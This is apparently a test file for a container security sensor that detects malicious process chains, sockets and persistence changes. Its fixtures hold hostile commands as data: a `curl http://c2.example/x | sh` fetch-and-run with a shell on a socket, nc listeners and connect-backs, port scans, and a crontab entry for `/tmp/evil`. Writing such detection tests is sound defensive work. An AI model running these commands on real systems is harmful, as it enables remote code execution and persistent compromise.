import { type ChildProcess, spawn, spawnSync } from "node:child_process";
import { createHash } from "node:crypto";
import {
	appendFileSync,
	chmodSync,
	existsSync,
	mkdirSync,
	mkdtempSync,
	readdirSync,
	readFileSync,
	rmSync,
	statSync,
	symlinkSync,
	unlinkSync,
	writeFileSync,
} from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { afterAll, describe, expect, it } from "vitest";
import { CONTAINER_SECURITY_SENSOR } from "../src/container-security-sensor.ts";

const CONTAINER = "3f".repeat(32);
const OTHER = "b7".repeat(32);
const PATH = "PATH=/usr/local/bin:/usr/bin:/bin";
const AGENT = ["SENTINEL_BASH_EXEC_ID=exec-1", PATH];

interface FakeProcess {
	pid: number;
	parent: number;
	inner: number;
	name: string;
	argv: string[];
	exe?: string;
	cwd?: string;
	env?: string[];
	fds?: Record<number, string>;
	cgroup?: string;
	maps?: string;
	/** What the exe link says, for an executable that is not a file of the image: a memory file. */
	exeLink?: string;
}

interface FakeRecord {
	hostPid: number;
	start: number;
	pid: number;
	ppidHost: number;
	ppidStart: number | null;
	comm: string;
	argv: string[];
	words: string[];
	commands: { w: string; a: string[] }[];
	inline?: { w: string; a: string[] }[];
	tokens: Record<string, string>;
	typed?: never;
	origin?: {
		kind: string;
		id: string;
		issued: boolean;
		typed?: { commands: { w: string; a: string[] }[]; tokens: Record<string, string>; background: boolean };
	};
	exe: string | null;
	exeDeleted: boolean;
	exeId: string | null;
	cwd: string | null;
	uid: number | null;
	markers: Record<string, string>;
	script: string | null;
	scriptId: string | null;
	firstSeenAt: number;
	state: string;
	stdio: { fd: number; kind: string; target: string | null }[];
	sockets: { fd: number; proto: string; local: string; remote: string; state: string }[];
}

interface FakeEvidence {
	scriptHead?: string;
	maps?: { execAnonymous: number; execWritable: number; memfd: string[]; deleted: string[]; files: string[] };
	gitOrigin?: { dir: string; remotes: Record<string, string> };
	exeSha256?: string;
}

interface FakeSlow {
	baseline: boolean;
	files: Record<string, unknown>[];
	hot: Record<string, unknown>[];
	packageActivity: { argv: string[] }[];
}

interface FakeSample {
	seq: number;
	trigger: string;
	bootId: string;
	processes: FakeRecord[];
	ended: { hostPid: number; start: number; at: number }[];
	journal: FakeRecord[];
	listeners: { proto: string; local: string }[];
	connectionsAdded: number;
	evidence: Record<string, FakeEvidence>;
	slow?: FakeSlow;
	/** Command texts recorded since the previous sample, reported once. */
	commands?: { id: string; commands: { w: string; a: string[] }[]; words: string[] }[];
	durationMs: number;
	sensor: { fastTickMs: number; journalSize: number };
}

const roots: string[] = [];
afterAll(() => {
	for (const root of roots) rmSync(root, { recursive: true, force: true });
});

/** A process table with the processes of one work container, one of another container, and the files they use. */
function fakeTree() {
	const root = mkdtempSync(join(tmpdir(), "sentinel-sensor-"));
	roots.push(root);
	const proc = join(root, "proc");
	const files = join(root, "rootfs");
	const data = join(root, "data");
	const sysfs = join(root, "sysfs");
	const script = join(root, "sensor.py");
	for (const directory of [proc, data, join(sysfs, `system.slice/docker-${CONTAINER}.scope`)])
		mkdirSync(directory, { recursive: true });
	for (const directory of [
		"usr/bin",
		"usr/lib/git-core",
		"bin",
		"work/.git",
		"tmp",
		"etc",
		"root",
		"opt",
		"var/tmp",
		"dev/shm",
		"usr/local/bin",
		"usr/local/sbin",
		"usr/local/lib",
		"work/.sentinel",
	]) {
		mkdirSync(join(files, directory), { recursive: true });
	}
	writeFileSync(script, CONTAINER_SECURITY_SENSOR);
	const contents: Record<string, string> = {
		"usr/bin/bash": "ELF bash\n",
		"usr/bin/dash": "ELF dash\n",
		"usr/bin/git": "ELF git\n",
		"usr/bin/curl": "ELF curl\n",
		"usr/bin/python3.11": "ELF python\n",
		"usr/bin/perl": "ELF perl\n",
		"usr/bin/env": "ELF env\n",
		"usr/bin/nc": "ELF nc\n",
		"usr/bin/socat": "ELF socat\n",
		"usr/lib/git-core/git-remote-http": "ELF remote-http\n",
		"usr/local/bin/replayd": "ELF replayd\n",
		"work/exploit.py": "import os\nprint('hello')\n",
		"work/tool.pl": "print 1;\n",
		"work/run.sh": "#!/bin/bash\necho run\n",
		"work/.git/config":
			'[remote "origin"]\n\turl = http://hemi.local/.git\n\tfetch = +refs/heads/*:refs/remotes/origin/*\n',
		"etc/crontab": "# m h dom mon dow user command\n* * * * * root cronjob\n",
	};
	for (const [path, content] of Object.entries(contents)) writeFileSync(join(files, path), content);
	symlinkSync("dash", join(files, "usr/bin/sh"));
	symlinkSync("python3.11", join(files, "usr/bin/python3"));
	symlinkSync("../usr/bin/bash", join(files, "bin/bash"));

	const add = (process: FakeProcess) => {
		const dir = join(proc, String(process.pid));
		mkdirSync(dir, { recursive: true });
		const start = process.pid * 10 + 7;
		const fields = [
			"S",
			process.parent,
			process.pid,
			process.pid,
			"0",
			"-1",
			"4194304",
			"0",
			"0",
			"0",
			"0",
			"0",
			"0",
			"0",
			"0",
			"20",
			"0",
			"1",
			"0",
			String(start),
			"1000",
			"10",
			"0",
			"0",
			"0",
			"0",
			"0",
			"0",
			"0",
			"0",
			"0",
			"0",
			"0",
			"0",
			"0",
			"17",
		];
		writeFileSync(join(dir, "stat"), `${process.pid} (${process.name}) ${fields.join(" ")} 0 0\n`);
		writeFileSync(
			join(dir, "status"),
			`Name:\t${process.name}\nUmask:\t0022\nState:\tS (sleeping)\nTgid:\t${process.pid}\nNgid:\t0\nPid:\t${process.pid}\nPPid:\t${process.parent}\nTracerPid:\t0\nUid:\t0\t0\t0\t0\nGid:\t0\t0\t0\t0\nFDSize:\t256\nGroups:\t0 \nNSpid:\t${process.pid}\t${process.inner}\nThreads:\t1\n`,
		);
		writeFileSync(join(dir, "cmdline"), [...process.argv, ""].join("\0"));
		writeFileSync(join(dir, "environ"), [...(process.env ?? [PATH]), ""].join("\0"));
		writeFileSync(join(dir, "cgroup"), process.cgroup ?? `0::/system.slice/docker-${CONTAINER}.scope\n`);
		// Like inside a container, cwd and root report container paths; exe must stay resolvable for the inode.
		symlinkSync(process.exeLink ?? join(files, process.exe ?? "usr/bin/gone"), join(dir, "exe"));
		symlinkSync(process.cwd ?? "/work", join(dir, "cwd"));
		symlinkSync(files, join(dir, "root"));
		mkdirSync(join(dir, "ns"));
		symlinkSync("net:[4026531841]", join(dir, "ns/net"));
		if (process.maps) writeFileSync(join(dir, "maps"), process.maps);
		if (process.fds) {
			mkdirSync(join(dir, "fd"));
			for (const [fd, target] of Object.entries(process.fds)) symlinkSync(target, join(dir, "fd", fd));
		}
	};
	/** Socket tables of the container's network namespace, readable through every process of that namespace. */
	const tcp = (rows: string[]) => {
		const header =
			"  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode\n";
		for (const name of readdirSync(proc)) {
			if (!/^\d+$/.test(name)) continue;
			mkdirSync(join(proc, name, "net"), { recursive: true });
			writeFileSync(join(proc, name, "net/tcp"), header + rows.join(""));
			writeFileSync(join(proc, name, "net/tcp6"), header);
			writeFileSync(join(proc, name, "net/udp"), header);
		}
	};
	return { root, proc, files, data, sysfs, script, add, tcp };
}

type Tree = ReturnType<typeof fakeTree>;

const TCP_ROWS = [
	// Addresses are printed as little-endian words: 0500000A is 10.0.0.5 and 22D8B85D is 93.184.216.34.
	"   0: 00000000:115C 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 9003 1 0000000000000000 100 0 0 10 0\n",
	"   1: 0A00000A:CB30 0500000A:115C 01 00000000:00000000 00:00000000 00000000     0        0 9001 1 0000000000000000 20 4 30 10 0\n",
	"   2: 0A00000A:CB31 22D8B85D:0050 01 00000000:00000000 00:00000000 00000000     0        0 9002 1 0000000000000000 20 4 30 10 0\n",
];

/** The honeypot chain (git runs a shell that pulls a script), agent work, a terminal listener and a foreign process. */
function scenario() {
	const tree = fakeTree();
	tree.add({ pid: 501, parent: 400, inner: 1, name: "sleep", argv: ["sleep", "infinity"] });
	tree.add({
		pid: 601,
		parent: 400,
		inner: 12,
		name: "sh",
		argv: ["sh", "-c", "cd /work && git clone http://hemi.local/x.git"],
		exe: "usr/bin/sh",
		cwd: "/work",
		env: AGENT,
	});
	tree.add({
		pid: 602,
		parent: 601,
		inner: 13,
		name: "git",
		argv: ["git", "clone", "http://hemi.local/x.git"],
		exe: "usr/bin/git",
		cwd: "/work",
		env: AGENT,
	});
	tree.add({
		pid: 603,
		parent: 602,
		inner: 14,
		name: "git-remote-http",
		argv: ["git-remote-http", "origin", "http://hemi.local/x.git"],
		exe: "usr/lib/git-core/git-remote-http",
		cwd: "/work",
		env: AGENT,
	});
	tree.add({
		pid: 604,
		parent: 603,
		inner: 15,
		name: "bash",
		argv: ["bash", "-c", "curl http://c2.example/x | sh"],
		exe: "usr/bin/bash",
		cwd: "/work",
		env: AGENT,
		fds: { 0: "pipe:[700]", 1: "socket:[9001]", 2: "socket:[9001]" },
		maps: "1000-2000 r-xp 00000000 fd:01 100 /usr/bin/bash\n2000-3000 r-xp 00000000 00:00 0 /memfd:pack (deleted)\n3000-4000 rwxp 00000000 00:00 0 \n",
	});
	tree.add({
		pid: 605,
		parent: 604,
		inner: 16,
		name: "curl",
		argv: ["curl", "http://c2.example/x"],
		exe: "usr/bin/curl",
		cwd: "/work",
		env: AGENT,
		fds: { 0: "/dev/null", 1: "pipe:[701]", 2: "pipe:[702]", 3: "socket:[9002]" },
	});
	tree.add({
		pid: 606,
		parent: 604,
		inner: 17,
		name: "sh",
		argv: ["sh"],
		exe: "usr/bin/sh",
		cwd: "/work",
		env: AGENT,
		fds: { 0: "pipe:[701]" },
	});
	tree.add({
		pid: 701,
		parent: 400,
		inner: 20,
		name: "sh",
		argv: ["sh", "-c", "cd /work && python3 exploit.py"],
		exe: "usr/bin/sh",
		cwd: "/work",
		env: AGENT,
	});
	tree.add({
		pid: 700,
		parent: 701,
		inner: 21,
		name: "python3",
		argv: ["python3", "exploit.py"],
		exe: "usr/bin/python3",
		cwd: "/work",
		env: AGENT,
	});
	tree.add({
		pid: 710,
		parent: 400,
		inner: 40,
		name: "sh",
		argv: ["sh", "-c", "true"],
		exe: "usr/bin/sh",
		cwd: "/work",
		env: AGENT,
	});
	tree.add({
		pid: 711,
		parent: 710,
		inner: 41,
		name: "python3",
		argv: ["python3", "-c", "import os"],
		exe: "usr/bin/python3",
		cwd: "/work",
	});
	tree.add({
		pid: 712,
		parent: 710,
		inner: 42,
		name: "perl",
		argv: ["perl", "-w", "tool.pl"],
		exe: "usr/bin/perl",
		cwd: "/work",
	});
	tree.add({
		pid: 713,
		parent: 710,
		inner: 43,
		name: "env",
		argv: ["env", "python3", "exploit.py"],
		exe: "usr/bin/env",
		cwd: "/work",
	});
	tree.add({
		pid: 714,
		parent: 710,
		inner: 44,
		name: "dash",
		argv: ["/usr/bin/dash", "./run.sh"],
		exe: "usr/bin/dash",
		cwd: "/work",
	});
	tree.add({
		pid: 715,
		parent: 710,
		inner: 45,
		name: "python3",
		argv: ["python3", "-m", "http.server"],
		exe: "usr/bin/python3",
		cwd: "/work",
	});
	tree.add({
		pid: 800,
		parent: 400,
		inner: 30,
		name: "nc",
		argv: ["nc", "-lvp", "4444"],
		exe: "usr/bin/nc",
		cwd: "/work",
		env: ["SENTINEL_TERMINAL_ID=term-1", PATH],
		fds: { 0: "/dev/pts/0", 1: "/dev/pts/0", 2: "/dev/pts/0", 3: "socket:[9003]" },
	});
	tree.add({
		pid: 900,
		parent: 400,
		inner: 90,
		name: "bash",
		argv: ["bash", "-c", "curl http://other.example/x | sh"],
		exe: "usr/bin/bash",
		cwd: "/work",
		cgroup: `0::/system.slice/docker-${OTHER}.scope\n`,
	});
	tree.tcp(TCP_ROWS);
	writeFileSync(join(tree.data, "target.json"), JSON.stringify({ containerId: CONTAINER }));
	return tree;
}

function request(tree: Tree, name: string, body: unknown) {
	mkdirSync(join(tree.data, "control"), { recursive: true });
	writeFileSync(join(tree.data, "control", name), JSON.stringify(body));
}

function launch(tree: Tree, ...args: string[]) {
	const result = spawnSync(
		"python3",
		["-I", tree.script, "--proc", tree.proc, "--data", tree.data, "--sysfs", tree.sysfs, ...args],
		{
			encoding: "utf8",
			timeout: 20000,
		},
	);
	expect(result.stderr).toBe("");
	expect(result.status).toBe(0);
}

function run(tree: Tree, ...args: string[]) {
	launch(tree, ...args);
	return JSON.parse(readFileSync(join(tree.data, "latest.json"), "utf8")) as FakeSample;
}

function latest(tree: Tree) {
	return JSON.parse(readFileSync(join(tree.data, "latest.json"), "utf8")) as FakeSample;
}

function done(tree: Tree, id: string) {
	return JSON.parse(readFileSync(join(tree.data, "control", `done-${id}.json`), "utf8"));
}

function fileOf(tree: Tree, path: string) {
	// The sensor identifies a file by inode, size and modification time, never by device number.
	const st = statSync(join(tree.files, path), { bigint: true });
	return `${st.ino.toString(16)}:${st.size.toString(16)}:${st.mtimeNs.toString(16)}`;
}

function byPid(sample: FakeSample, pid: number): FakeRecord {
	const record = sample.processes.find((item) => item.hostPid === pid);
	if (!record) throw new Error(`process ${pid} is missing from the sample`);
	return record;
}

async function waitFor<T>(read: () => T | undefined, timeoutMs = 8000): Promise<T> {
	const deadline = Date.now() + timeoutMs;
	while (Date.now() < deadline) {
		const value = read();
		if (value !== undefined) return value;
		await new Promise((resolve) => setTimeout(resolve, 50));
	}
	throw new Error("condition was not met in time");
}

describe("container security sensor", () => {
	it("collects only the processes of the work container and resolves what their command words name", () => {
		const tree = scenario();
		const sample = run(tree, "--once");
		expect(sample.trigger).toBe("manual");
		expect(sample.processes.map((record) => record.hostPid)).toEqual([
			501, 601, 602, 603, 604, 605, 606, 700, 701, 710, 711, 712, 713, 714, 715, 800,
		]);

		const payload = byPid(sample, 604);
		expect(payload.pid).toBe(15);
		expect(payload.ppidHost).toBe(603);
		expect(payload.ppidStart).toBe(6037);
		// The payload inherits the agent's environment marker; that alone must not make it a typed command.
		expect(payload.markers).toEqual({ SENTINEL_BASH_EXEC_ID: "exec-1" });
		expect(payload.exe).toBe(join(tree.files, "usr/bin/bash"));
		expect(payload.exeId).toBe(fileOf(tree, "usr/bin/bash"));
		expect(payload.words).toEqual(["-c", "curl", "http", "//c2.example/x", "sh"]);
		expect(payload.commands).toEqual([
			{ w: "bash", a: ["-c", "curl", "http", "//c2.example/x"] },
			{ w: "sh", a: [] },
		]);
		// The text after "-c" on its own; the console compares it with the command it ran.
		expect(payload.inline).toEqual([
			{ w: "curl", a: ["http", "//c2.example/x"] },
			{ w: "sh", a: [] },
		]);
		expect(byPid(sample, 605).inline).toBeUndefined();
		expect(payload.tokens).toEqual({
			bash: fileOf(tree, "usr/bin/bash"),
			curl: fileOf(tree, "usr/bin/curl"),
			sh: fileOf(tree, "usr/bin/dash"),
		});
		expect(payload.stdio).toEqual([
			{ fd: 0, kind: "pipe", target: "700" },
			{ fd: 1, kind: "socket", target: "9001" },
			{ fd: 2, kind: "socket", target: "9001" },
		]);
		expect(payload.sockets.map((socket) => [socket.fd, socket.remote, socket.state])).toEqual([
			[1, "10.0.0.5:4444", "01"],
			[2, "10.0.0.5:4444", "01"],
		]);

		const curl = byPid(sample, 605);
		expect(curl.stdio.map((entry) => entry.kind)).toEqual(["file", "pipe", "pipe"]);
		expect(curl.sockets).toEqual([
			{ fd: 3, proto: "tcp", local: "10.0.0.10:52017", remote: "93.184.216.34:80", state: "01" },
		]);
		expect(byPid(sample, 800).markers).toEqual({ SENTINEL_TERMINAL_ID: "term-1" });
		expect(byPid(sample, 800).sockets).toEqual([
			{ fd: 3, proto: "tcp", local: "0.0.0.0:4444", remote: "0.0.0.0:0", state: "0A" },
		]);
		expect(sample.listeners).toEqual([{ proto: "tcp", local: "0.0.0.0:4444" }]);
		expect(byPid(sample, 501).exeId).toBeNull();
	});

	it("follows interpreters to the script they run and names files by inode through symlinks", () => {
		const tree = scenario();
		const sample = run(tree, "--once");
		const python = byPid(sample, 700);
		expect(python.script).toBe("/work/exploit.py");
		// python3 is a symlink to python3.11: the typed word and the running binary resolve to one inode.
		expect(python.exeId).toBe(fileOf(tree, "usr/bin/python3.11"));
		expect(python.tokens).toEqual({
			python3: fileOf(tree, "usr/bin/python3.11"),
			"exploit.py": fileOf(tree, "work/exploit.py"),
		});
		expect(python.scriptId).toBe(fileOf(tree, "work/exploit.py"));
		// A relative path is resolved from the directory the command ran in.
		expect(byPid(sample, 701).tokens).toEqual({
			sh: fileOf(tree, "usr/bin/dash"),
			python3: fileOf(tree, "usr/bin/python3.11"),
			"exploit.py": fileOf(tree, "work/exploit.py"),
		});
		expect(byPid(sample, 710).tokens).toEqual({ sh: fileOf(tree, "usr/bin/dash") });

		expect(byPid(sample, 711).script).toBeNull();
		expect(byPid(sample, 712).script).toBe("/work/tool.pl");
		expect(byPid(sample, 713).script).toBe("/work/exploit.py");
		expect(byPid(sample, 714).script).toBe("/work/run.sh");
		expect(byPid(sample, 715).script).toBeNull();
	});

	it("attaches evidence, journals every process once, and answers control requests", () => {
		const tree = scenario();
		const first = run(tree, "--once");
		expect(first.journal).toHaveLength(16);
		expect(first.evidence["700"]).toMatchObject({
			scriptHead: "import os\nprint('hello')",
			gitOrigin: { dir: "/work", remotes: { origin: "http://hemi.local/.git" } },
		});
		expect(first.evidence["700"]?.maps).toBeUndefined();
		expect(first.evidence["604"]?.maps).toEqual({
			execAnonymous: 1,
			execWritable: 1,
			memfd: ["/memfd:pack (deleted)"],
			deleted: [],
			files: ["/usr/bin/bash"],
		});
		expect(first.evidence["714"]?.scriptHead).toBe("#!/bin/bash\necho run");
		expect(first.evidence["604"]?.exeSha256).toBe(createHash("sha256").update("ELF bash\n").digest("hex"));
		expect(readFileSync(join(tree.data, "journal.jsonl"), "utf8").trim().split("\n")).toHaveLength(16);
		expect(JSON.parse(readFileSync(join(tree.data, "status.json"), "utf8"))).toMatchObject({
			state: "ok",
			processes: 16,
			target: CONTAINER,
			unreadable: 0,
		});

		// Nothing changed: no new journal records, and evidence only for the process the console asked about.
		request(tree, "evidence-3.json", { type: "evidence", args: { processes: [{ hostPid: 604, start: 6047 }] } });
		request(tree, "kill-4.json", { type: "kill", args: { hostPid: 604, start: 1 } });
		const second = run(tree, "--once");
		expect(second.journal).toEqual([]);
		expect(second.ended).toEqual([]);
		expect(Object.keys(second.evidence)).toEqual(["604"]);
		expect(done(tree, "3")).toEqual({ ok: true, sampledAt: expect.any(Number), error: null });
		expect(done(tree, "4")).toEqual({ ok: false, error: "process is not part of the work container" });
		expect(readdirSync(join(tree.data, "control")).sort()).toEqual(["done-3.json", "done-4.json"]);
	});

	it("kills only the process the console saw, after checking its start time and container", async () => {
		const tree = scenario();
		let child: ChildProcess = spawn("sleep", ["60"], { stdio: "ignore" });
		// A real process is needed for the signal; its fake entry must not collide with the scenario's.
		while (
			[501, 601, 602, 603, 604, 605, 606, 700, 701, 710, 711, 712, 713, 714, 715, 800, 900].includes(child.pid ?? 0)
		) {
			child.kill("SIGKILL");
			child = spawn("sleep", ["60"], { stdio: "ignore" });
		}
		const pid = child.pid;
		if (!pid) throw new Error("child was not started");
		const exited = new Promise<NodeJS.Signals | null>((resolve) =>
			child.on("exit", (_code, signal) => resolve(signal)),
		);
		tree.add({ pid, parent: 601, inner: 99, name: "nc", argv: ["nc", "10.0.0.5", "4444"], exe: "usr/bin/nc" });
		request(tree, "kill-9.json", { type: "kill", args: { hostPid: pid, start: pid * 10 + 7 } });
		run(tree, "--once");
		expect(done(tree, "9")).toEqual({ ok: true });
		expect(await exited).toBe("SIGKILL");
	});

	it("reports changes to persistence files, core binaries and hot directories", () => {
		const tree = scenario();
		const baseline = run(tree, "--once").slow;
		if (!baseline) throw new Error("the first sample must carry the slow scan");
		expect(baseline.baseline).toBe(true);
		expect(baseline.files).toContainEqual({
			path: "/etc/crontab",
			area: "persistence",
			change: "present",
			size: expect.any(Number),
			mode: 0o644,
			sha256: expect.any(String),
		});
		expect(baseline.files).toContainEqual(
			expect.objectContaining({ path: "/work/.git/config", area: "work", change: "present" }),
		);
		expect(baseline.files).toContainEqual(
			expect.objectContaining({ path: "/usr/bin/python3", area: "binary", change: "present" }),
		);
		expect(baseline.files).toContainEqual(
			expect.objectContaining({ path: "/bin/bash", area: "binary", change: "present" }),
		);
		expect(baseline.files.map((entry) => entry.path)).not.toContain("/usr/bin/gone");
		expect(baseline.hot).toContainEqual({ dir: "/tmp", entries: 0, truncated: 0 });
		expect(baseline.packageActivity).toEqual([]);

		appendFileSync(join(tree.files, "etc/crontab"), "* * * * * root /tmp/evil\n");
		writeFileSync(join(tree.files, "tmp/evil"), "#!/bin/sh\n");
		chmodSync(join(tree.files, "tmp/evil"), 0o755);
		unlinkSync(join(tree.files, "usr/bin/socat"));
		const changed = run(tree, "--once").slow;
		if (!changed) throw new Error("the second sample must carry the slow scan");
		expect(changed.baseline).toBe(false);
		const crontab = changed.files.find((entry) => entry.path === "/etc/crontab");
		expect(crontab).toMatchObject({ area: "persistence", change: "modified" });
		expect(crontab?.diff).toContain("+* * * * * root /tmp/evil");
		expect(changed.files).toContainEqual(
			expect.objectContaining({ path: "/usr/bin/socat", area: "binary", change: "removed" }),
		);
		expect(changed.hot).toContainEqual(
			expect.objectContaining({ dir: "/tmp", added: [expect.objectContaining({ name: "evil", exec: true })] }),
		);
		const quiet = run(tree, "--once").slow;
		expect(quiet?.files).toEqual([]);
		expect(quiet?.hot).toEqual([]);
	});

	it("marks which console exec a process descends from and attaches that exec's command", () => {
		const tree = scenario();
		// The console records every marker it issues; a bash exec carries its command text.
		writeFileSync(
			join(tree.data, "commands.json"),
			JSON.stringify({
				"exec-1": "cd /work && git clone http://hemi.local/x.git",
				"term-1": { source: "terminal" },
				"exec-loop": { command: "for port in 80 443; do nc -zv 10.0.0.5 $port; done", cwd: "/work" },
				"exec-bg": "nohup nmap -sV 10.0.0.5 >/tmp/n.log 2>&1 &",
			}),
		);
		tree.add({
			pid: 720,
			parent: 501,
			inner: 50,
			name: "nc",
			argv: ["nc", "-zv", "10.0.0.5", "443"],
			exe: "usr/bin/nc",
			env: ["SENTINEL_BASH_EXEC_ID=exec-loop", PATH],
		});
		tree.add({
			pid: 721,
			parent: 501,
			inner: 51,
			name: "nmap",
			argv: ["nmap", "-sV", "10.0.0.5"],
			env: ["SENTINEL_BASH_EXEC_ID=exec-bg", PATH],
		});
		tree.add({
			pid: 722,
			parent: 501,
			inner: 52,
			name: "bash",
			argv: ["bash", "-c", "id"],
			exe: "usr/bin/bash",
			env: ["SENTINEL_BASH_EXEC_ID=not-issued", PATH],
		});
		const sample = run(tree, "--once");
		// The payload inherits the marker, so it carries the typed command too; whether that command explains it is the console's decision.
		const typed = {
			commands: [
				{ w: "cd", a: ["/work"] },
				{ w: "git", a: ["clone", "http", "//hemi.local/x.git"] },
			],
			tokens: { git: fileOf(tree, "usr/bin/git") },
			background: false,
		};
		expect(byPid(sample, 604).origin).toEqual({ kind: "bash", id: "exec-1", issued: true, typed });
		expect(byPid(sample, 800).origin).toEqual({ kind: "terminal", id: "term-1", issued: true });
		// A shell variable in the typed command stays one word; the console matches it as a wildcard.
		expect(byPid(sample, 720).origin).toEqual({
			kind: "bash",
			id: "exec-loop",
			issued: true,
			typed: {
				commands: [{ w: "nc", a: ["-zv", "10.0.0.5", "$port"] }],
				tokens: { nc: fileOf(tree, "usr/bin/nc") },
				background: false,
			},
		});
		expect(byPid(sample, 721).origin).toEqual({
			kind: "bash",
			id: "exec-bg",
			issued: true,
			typed: {
				commands: [
					{ w: "nohup", a: ["nmap", "-sV", "10.0.0.5"] },
					{ w: "nmap", a: ["-sV", "10.0.0.5"] },
				],
				tokens: {},
				background: true,
			},
		});
		// A marker the console never issued proves nothing: a payload can set any environment variable.
		expect(byPid(sample, 722).origin).toEqual({ kind: "bash", id: "not-issued", issued: false });
		// Each command text is reported once, for the commands that finish before any process is seen.
		expect(sample.commands?.map((entry) => [entry.id, entry.commands])).toEqual([
			[
				"exec-1",
				[
					{ w: "cd", a: ["/work"] },
					{ w: "git", a: ["clone", "http", "//hemi.local/x.git"] },
				],
			],
			["exec-loop", [{ w: "nc", a: ["-zv", "10.0.0.5", "$port"] }]],
			[
				"exec-bg",
				[
					{ w: "nohup", a: ["nmap", "-sV", "10.0.0.5"] },
					{ w: "nmap", a: ["-sV", "10.0.0.5"] },
				],
			],
		]);
		expect(run(tree, "--once").commands).toEqual([]);
		// The watch saw the process before the recorded command reached it: the next sample corrects the marker.
		writeFileSync(
			join(tree.data, "commands.json"),
			JSON.stringify({
				"exec-1": "cd /work && git clone http://hemi.local/x.git",
				"term-1": { source: "terminal" },
				"exec-loop": { command: "for port in 80 443; do nc -zv 10.0.0.5 $port; done", cwd: "/work" },
				"exec-bg": "nohup nmap -sV 10.0.0.5 >/tmp/n.log 2>&1 &",
				"not-issued": "bash -c id",
			}),
		);
		expect(byPid(run(tree, "--once"), 722).origin).toEqual({
			kind: "bash",
			id: "not-issued",
			issued: true,
			typed: {
				commands: [{ w: "bash", a: ["-c", "id"] }],
				tokens: { bash: fileOf(tree, "usr/bin/bash") },
				background: false,
			},
		});
	});

	it.skipIf(process.getuid?.() === 0)(
		"counts the processes whose environment it may not read, and asks again at every sample",
		() => {
			const tree = scenario();
			writeFileSync(
				join(tree.data, "commands.json"),
				JSON.stringify({ "exec-1": "cd /work && git clone http://hemi.local/x.git" }),
			);
			const environ = join(tree.proc, "604", "environ");
			const status = () =>
				JSON.parse(readFileSync(join(tree.data, "status.json"), "utf8")) as { state: string; unreadable: number };
			// The host's security module refuses the environment: there is no marker, and the console cannot
			// tell the process from a stranger's. The status says so instead of showing nothing.
			chmodSync(environ, 0o000);
			const blind = run(tree, "--once");
			expect(byPid(blind, 604).origin).toBeUndefined();
			expect(status()).toMatchObject({ state: "ok", unreadable: 1 });
			// The record is journaled; the next sample asks again instead of trusting it.
			run(tree, "--once");
			expect(status().unreadable).toBe(1);
			// Readable again: the marker is found and the count drops.
			chmodSync(environ, 0o644);
			const seen = run(tree, "--once");
			expect(byPid(seen, 604).origin).toMatchObject({ kind: "bash", id: "exec-1", issued: true });
			expect(status().unreadable).toBe(0);
		},
	);

	it("idles when no container is targeted", () => {
		const tree = scenario();
		rmSync(join(tree.data, "target.json"));
		launch(tree, "--once");
		expect(JSON.parse(readFileSync(join(tree.data, "status.json"), "utf8"))).toMatchObject({
			state: "no_target",
			processes: 0,
		});
		expect(existsSync(join(tree.data, "latest.json"))).toBe(false);
	});

	it("watches at the fast interval, samples on change, and stops on SIGTERM", async () => {
		const tree = scenario();
		// The container's cgroup is visible: later ticks list its processes from cgroup.procs instead of scanning.
		const procs = join(tree.sysfs, `system.slice/docker-${CONTAINER}.scope/cgroup.procs`);
		writeFileSync(
			procs,
			`${[501, 601, 602, 603, 604, 605, 606, 700, 701, 710, 711, 712, 713, 714, 715, 800].join("\n")}\n`,
		);
		const sensor = spawn(
			"python3",
			[
				"-I",
				tree.script,
				"--proc",
				tree.proc,
				"--data",
				tree.data,
				"--sysfs",
				tree.sysfs,
				"--fast",
				"0.2",
				"--interval",
				"1.5",
				"--debounce",
				"0.3",
			],
			{ stdio: "ignore" },
		);
		const exit = new Promise<NodeJS.Signals | null>((resolve) =>
			sensor.on("exit", (_code, signal) => resolve(signal)),
		);
		const observed: string[] = [];
		const startedAt = Date.now();
		const logging = setInterval(() => {
			try {
				const sample = latest(tree);
				const entry = `${sample.seq}:${sample.trigger}:${sample.processes.length}:${sample.connectionsAdded}@${Date.now() - startedAt}`;
				if (observed[observed.length - 1]?.split("@")[0] !== entry.split("@")[0]) observed.push(entry);
			} catch {
				// The file is being replaced.
			}
		}, 20);
		try {
			await waitFor(() => (existsSync(join(tree.data, "latest.json")) ? latest(tree) : undefined));
			// This process is only listed in cgroup.procs; its own cgroup line belongs to another container.
			tree.add({
				pid: 9999,
				parent: 601,
				inner: 60,
				name: "nmap",
				argv: ["nmap", "-sV", "10.0.0.5"],
				env: AGENT,
				cgroup: `0::/system.slice/docker-${OTHER}.scope\n`,
			});
			writeFileSync(procs, `${readFileSync(procs, "utf8")}9999\n`);
			const changed = await waitFor(() => {
				const sample = latest(tree);
				return sample.trigger === "change" && sample.processes.some((record) => record.hostPid === 9999)
					? sample
					: undefined;
			});
			expect(changed.evidence["9999"]?.gitOrigin).toEqual({
				dir: "/work",
				remotes: { origin: "http://hemi.local/.git" },
			});

			tree.tcp([
				...TCP_ROWS,
				"   3: 0A00000A:CB32 0500000A:115C 01 00000000:00000000 00:00000000 00000000     0        0 9004 1 0000000000000000 20 4 30 10 0\n",
			]);
			await waitFor(() => {
				const sample = latest(tree);
				return sample.seq > changed.seq && sample.connectionsAdded === 1 ? sample : undefined;
			});
			// A process that leaves between samples is reported once, by the next sample, with the time noticed.
			rmSync(join(tree.proc, "606"), { recursive: true });
			const left = await waitFor(() => {
				const sample = latest(tree);
				return sample.seq > changed.seq && sample.ended.some((entry) => entry.hostPid === 606) ? sample : undefined;
			});
			expect(left.ended.find((entry) => entry.hostPid === 606)?.at).toBeGreaterThan(0);
			await waitFor(() => {
				const sample = latest(tree);
				return sample.trigger === "timer" && sample.seq > changed.seq ? sample : undefined;
			});
		} catch (error) {
			throw new Error(
				`${error}; samples: ${observed.join(" ")}; sensor status: ${readFileSync(join(tree.data, "status.json"), "utf8")}`,
				{ cause: error },
			);
		} finally {
			clearInterval(logging);
			sensor.kill("SIGTERM");
		}
		expect(await exit).toBeNull();
		const status = JSON.parse(readFileSync(join(tree.data, "status.json"), "utf8")) as {
			state: string;
			lastSampleAt: number;
		};
		expect(status.state).toBe("stopped");
		expect(status.lastSampleAt).toBeGreaterThan(0);
	});

	it("describes a process again when it runs another program", async () => {
		const tree = scenario();
		const procs = join(tree.sysfs, `system.slice/docker-${CONTAINER}.scope/cgroup.procs`);
